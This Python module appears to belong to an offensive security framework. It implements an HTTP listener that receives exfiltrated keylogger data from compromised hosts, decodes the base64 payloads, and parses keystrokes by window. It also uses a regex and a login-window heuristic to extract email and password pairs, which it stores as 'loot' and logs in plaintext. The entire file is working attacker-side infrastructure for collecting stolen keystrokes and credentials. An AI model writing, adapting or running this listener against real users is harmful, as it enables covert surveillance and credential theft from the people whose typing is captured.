import base64, http.server, os, queue, re, socket, socketserver, threading, time
from datetime import datetime, timezone
from core.colors import Colors

_HDR = re.compile(r"<<([^|>]+)\|\s*([^>]*)>>")
_CRED = re.compile(r"([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})\s*[\t\r\n ]+\s*([^\t\r\n ]{6,})")

class KLListener:
    def __init__(self, engine, target, lhost, lport, exfil, sid):
        self.engine, self.target, self.lhost, self.lport, self.exfil, self.sid = engine, target, lhost, int(lport), exfil, sid
        self.queue = queue.Queue(); self.cred_count = 0; self.keystroke_count = 0
        self._stop = threading.Event(); self._server = None
    def accept_chunk(self, text):
        if not text: return
        parts = _HDR.split(text); entries = []
        idx = 1
        while idx + 2 < len(parts) + 1:
            try: entries.append({"window_proc": parts[idx].strip(), "window_title": parts[idx+1].strip(), "keys": parts[idx+2] if idx+2 < len(parts) else ""})
            except Exception: break
            idx += 3
        if not entries: entries = [{"window_proc": "?", "window_title": "?", "keys": text}]
        for e in entries:
            ts = datetime.now(timezone.utc).isoformat()
            full = {"ts": ts, **e, "sid": self.sid}
            self.keystroke_count += 1
            if self.engine.loot: self.engine.loot.add_keystroke(full)
            m = _CRED.search(e["keys"]) or (e["keys"].split("\t", 1) if "login" in e["window_title"].lower() and "\t" in e["keys"] else None)
            if m:
                u, p = (m.group(1), m.group(2)) if hasattr(m, "group") else (m[0], m[1])
                self.cred_count += 1
                if self.engine.loot: self.engine.loot.add_cred({"user": u, "secret": p, "kind": "password", "source": "keylogger", "target": self.target})
                self.engine.find(title=f"Keylogger cred: {u}", severity="critical", module="kl_listener", target=self.target, description=f"Captured in window {e['window_title']}", evidence=f"{u}:{p}", remediation="Rotate credentials; require MFA.")
            self.queue.put_nowait(full)
    def stop(self): self._stop.set()

def _mk_handler(listener):
    class H(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_POST(self):
            n = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(n) if n > 0 else b""
            txt = raw.decode("utf-8", "ignore")
            try: txt = base64.b64decode(txt).decode("utf-8", "ignore") or txt
            except Exception: pass
            if txt: listener.accept_chunk(txt)
            self.send_response(200); self.send_header("Content-Length", "0"); self.end_headers()
    return H

def start(engine, target, lhost, lport, exfil, sid):
    ls = KLListener(engine, target, lhost, lport, exfil, sid)
    try:
        class S(socketserver.ThreadingMixIn, http.server.HTTPServer):
            daemon_threads = True; allow_reuse_address = True
        srv = S(("0.0.0.0", int(lport)), _mk_handler(ls))
        threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.5}, daemon=True).start()
        ls._server = srv
        engine.log(f"kl_listener: HTTP on :{lport} sid={sid}")
        return ls
    except Exception as ex:
        Colors.err(f"kl_listener bind failed: {ex}"); return None

def stop(ls):
    if not ls: return
    ls.stop()
    if ls._server:
        try: ls._server.shutdown(); ls._server.server_close()
        except Exception: pass
